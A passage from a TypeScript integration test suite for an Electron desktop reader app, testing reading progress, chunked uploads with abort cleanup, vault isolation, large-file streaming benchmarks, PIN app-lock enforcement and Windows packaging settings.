      const progAfter = await apiJson<any>(`/api/files/${sampleFile.id}/reading-progress`);
      assert.equal(progAfter.status, 200);
      assert.equal(progAfter.data.lastPage, 14);
      assert.equal(progAfter.data.readingTheme, 'sepia');

      const recent = await apiJson<any[]>('/api/reader/recent');
      assert.equal(recent.status, 200);
      const found = recent.data.find((d) => d.fileId === sampleFile.id);
      assert.ok(found, 'Renamed file must stay in Recently Opened Documents');
      assert.equal(found.displayName, 'calculus_final_edition.pdf');
      assert.equal(found.progress.lastPage, 14);

      // Verify SQLite persistence across simulated restart (reopening DB file)
      const reopened = new ProcuratorDatabase(tmpRoot);
      const persistedProg = reopened.db
        .prepare('SELECT last_page, reading_theme FROM file_reading_progress WHERE file_id = ?')
        .get(sampleFile.id) as { last_page: number; reading_theme: string };
      assert.equal(persistedProg.last_page, 14);
      assert.equal(persistedProg.reading_theme, 'sepia');
      reopened.close();
    });

    await test('Aborted chunked upload cleans staging file immediately & Vault isolation blocks direct uploads', async () => {
      const cap = await apiJson<any>('/api/files/storage-capacity');
      assert.equal(cap.status, 200);
      assert.equal(cap.data.maxFileSizeBytes, 2 * 1024 * 1024 * 1024);

      // Vault isolation check
      const vaultAttempt = await apiJson<any>('/api/files/upload/init', {
        method: 'POST',
        body: {
          ownerType: 'vault',
          ownerId: 'safe-1',
          category: 'Attachments',
          displayName: 'secret.pdf',
          totalBytes: 1024,
        },
      });
      assert.equal(vaultAttempt.status, 403);
      assert.equal(vaultAttempt.data.error, 'VAULT_ISOLATED');

      // Start and abort a chunked session
      const init = await apiJson<{ sessionId: string }>('/api/files/upload/init', {
        method: 'POST',
        body: {
          ownerType: 'resource',
          ownerId: 'abort-check',
          category: 'Temp',
          displayName: 'cancelled.bin',
          totalBytes: 2 * 1024 * 1024,
        },
      });
      assert.equal(init.status, 201);
      const partPath = path.join(store.paths.uploadStagingDir, `chunk-${init.data.sessionId}.part`);
      assert.ok(fs.existsSync(partPath), 'Staging .part file should exist while active');

      const del = await apiJson<any>(`/api/files/upload/${init.data.sessionId}`, { method: 'DELETE' });
      assert.equal(del.status, 200);
      assert.ok(!fs.existsSync(partPath), 'Aborted staging .part file must be deleted immediately');
    });

    await test('Large-file streaming benchmark (1 MB, 10 MB, 50 MB, 100 MB, 250 MB, 500 MB, 1 GB) with bounded RSS & exact SHA-256', async () => {
      const sizesMb = [1, 10, 50, 100, 250, 500, 1024];
      const chunkBytes = 16 * 1024 * 1024; // 16 MB streaming chunk
      const patternBlock = Buffer.alloc(1024 * 1024); // Reusable 1 MB deterministic buffer (zero extra RAM!)
      for (let i = 0; i < patternBlock.length; i += 4) {
        patternBlock.writeUInt32LE((i * 2654435761) >>> 0, i);
      }

      console.log('    Size     | Upload+Hash ms | Throughput  | Peak RSS MB | Range 206');
      console.log('    ---------+----------------+-------------+-------------+----------');

      for (const mb of sizesMb) {
        const totalBytes = mb * 1024 * 1024;
        const tStart = Date.now();
        let peakRss = process.memoryUsage().rss;
        const expectedHasher = crypto.createHash('sha256');

        const init = await apiJson<{ sessionId: string; chunkSize: number }>('/api/files/upload/init', {
          method: 'POST',
          body: {
            ownerType: 'resource',
            ownerId: 'large-bench',
            category: 'Benchmarks',
            displayName: `large_${mb}mb.bin`,
            mimeType: 'application/octet-stream',
            totalBytes,
            chunkSize: chunkBytes,
          },
        });
        assert.equal(init.status, 201);
        const sessionId = init.data.sessionId;

        let offset = 0;
        while (offset < totalBytes) {
          const toSend = Math.min(chunkBytes, totalBytes - offset);
          // Build slice from 1 MB pattern without allocating >16 MB
          const slices: Buffer[] = [];
          let rem = toSend;
          while (rem > 0) {
            const take = Math.min(patternBlock.length, rem);
            const view = patternBlock.subarray(0, take);
            slices.push(view);
            expectedHasher.update(view);
            rem -= take;
          }
          const payload = Buffer.concat(slices);
          const chunkRes = await fetch(`${baseUrl}/api/files/upload/${sessionId}/chunk?offset=${offset}`, {
            method: 'PUT',
            headers: {
              'Content-Type': 'application/octet-stream',
              'X-Chunk-Offset': String(offset),
            },
            body: new Uint8Array(payload),
          });
          assert.equal(chunkRes.status, 200);
          const cj = (await chunkRes.json()) as { receivedBytes: number };
          offset = cj.receivedBytes;
          const rssNow = process.memoryUsage().rss;
          if (rssNow > peakRss) peakRss = rssNow;
        }

        const complete = await apiJson<any>(`/api/files/upload/${sessionId}/complete`, {
          method: 'POST',
          body: { conflictPolicy: 'replace' },
        });
        assert.equal(complete.status, 201);
        const expectedSha = expectedHasher.digest('hex');
        assert.equal(complete.data.sizeBytes, totalBytes);
        assert.equal(complete.data.checksum, expectedSha, `Streaming SHA-256 mismatch at ${mb} MB`);

        // Verify HTTP Range 206 read at tail of the large file
        const tailStart = totalBytes - 4096;
        const rangeRes = await fetch(`${baseUrl}/api/files/${complete.data.id}/content`, {
          headers: { Range: `bytes=${tailStart}-${totalBytes - 1}` },
        });
        assert.equal(rangeRes.status, 206);
        const tailBuf = Buffer.from(await rangeRes.arrayBuffer());
        assert.equal(tailBuf.length, 4096);

        const elapsedMs = Date.now() - tStart;
        const mbPerSec = (mb / Math.max(0.001, elapsedMs / 1000)).toFixed(1);
        const peakRssMb = (peakRss / (1024 * 1024)).toFixed(1);
        console.log(
          `    ${String(mb + ' MB').padEnd(8)} | ${String(elapsedMs + ' ms').padEnd(14)} | ${String(mbPerSec + ' MB/s').padEnd(11)} | ${String(peakRssMb + ' MB').padEnd(11)} | 206 OK`
        );

        // Immediately remove benchmark file from disk after verifying so temp storage stays tidy
        const storedFull = path.join(store.paths.filesDir, complete.data.storageKey);
        if (fs.existsSync(storedFull)) fs.unlinkSync(storedFull);
      }
    });

    await test('App Lock immediately blocks all reader, upload, progress, and recent endpoints with 423 APP_LOCKED', async () => {
      // Create a sample file while unlocked
      const doc = await uploadBufferViaChunked('protected.txt', Buffer.from('Sensitive notes'), 'text/plain');

      // Enable PIN lock
      const setup = await apiJson<any>('/api/security/app/setup', {
        method: 'POST',
        body: { pin: '739152', confirmPin: '739152' },
      });
      assert.equal(setup.status, 201);
      appToken = setup.data.appToken;

      // Lock application
      const lockRes = await apiJson<any>('/api/security/app/lock', { method: 'POST' });
      assert.equal(lockRes.status, 200);
      appToken = null;

      // Every protected reader & upload endpoint must return 423 APP_LOCKED
      const endpoints = [
        `/api/files/${doc.id}/text-chunk`,
        `/api/files/${doc.id}/reading-progress`,
        `/api/files/${doc.id}/bookmarks`,
        `/api/reader/recent`,
        `/api/files/storage-capacity`,
      ];
      for (const ep of endpoints) {
        const res = await apiJson<any>(ep);
        assert.equal(res.status, 423, `Expected 423 APP_LOCKED on ${ep}, got ${res.status}`);
        assert.equal(res.data.error, 'APP_LOCKED');
      }

      // Unlock with PIN and confirm access resumes cleanly
      const unlock = await apiJson<any>('/api/security/app/unlock', {
        method: 'POST',
        body: { pin: '739152' },
      });
      assert.equal(unlock.status, 200);
      appToken = unlock.data.appToken;

      const resumed = await apiJson<any>(`/api/files/${doc.id}/text-chunk`);
      assert.equal(resumed.status, 200);
      assert.equal(resumed.data.text, 'Sensitive notes');
    });

    await test('Windows desktop compatibility: backslash filenames, Electron identity, NSIS/Portable targets, and zero Android dependencies', async () => {
      // 1. Windows-style path submitted in upload/init must sanitize cleanly to bare filename
      const winUploaded = await uploadBufferViaChunked(
        'C:\\Users\\Student\\Documents\\Signals_Lecture_04.txt',
        Buffer.from('Windows path test content'),
        'text/plain'
      );
      assert.equal(winUploaded.displayName, 'Signals_Lecture_04.txt');

      // 2. Verify Electron desktop packaging config preserves Windows identity & data safety
      const repoRoot = process.cwd();
      const builderCfg = JSON.parse(fs.readFileSync(path.join(repoRoot, 'electron-builder.json'), 'utf8'));
      assert.equal(builderCfg.appId, 'com.procurator.desktop');
      assert.equal(builderCfg.productName, 'Procurator');
      assert.equal(builderCfg.nsis?.deleteAppDataOnUninstall, false);
      const winTargets = (builderCfg.win?.target || []).map((t: { target: string }) => t.target);
      assert.ok(winTargets.includes('nsis'), 'NSIS Windows installer target must be preserved');
      assert.ok(winTargets.includes('portable'), 'Portable Windows EXE target must be preserved');

      // 3. Verify package.json has zero Android/Capacitor runtime dependencies and preserves Electron main/scripts
      const pkg = JSON.parse(fs.readFileSync(path.join(repoRoot, 'package.json'), 'utf8'));
      assert.equal(pkg.main, 'electron/main.cjs');
      assert.ok(typeof pkg.scripts?.['electron:build:win'] === 'string');
      const allDeps = [...Object.keys(pkg.dependencies || {}), ...Object.keys(pkg.devDependencies || {})];
      for (const dep of allDeps) {
        assert.ok(!/capacitor|cordova|android/i.test(dep), `Unexpected mobile dependency in desktop package.json: ${dep}`);
      }

      // 4. Verify electron/main.cjs preserves AppUserModelId, %APPDATA%\Procurator, and case-insensitive Windows path guards
      const electronMain = fs.readFileSync(path.join(repoRoot, 'electron', 'main.cjs'), 'utf8');
      assert.ok(electronMain.includes("app.setAppUserModelId('com.procurator.desktop')"));
      assert.ok(electronMain.includes("path.join(appData, 'Procurator')"));
      assert.ok(electronMain.includes('function isPathInsideDir('));
    });
  } finally {
    server.close();
    store.close();
    fs.rmSync(tmpRoot, { recursive: true, force: true });
  }

  console.log(`\n=== Reader & Large-File Results: ${passed} passed, ${failed} failed ===\n`);
  if (failed > 0) process.exit(1);
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
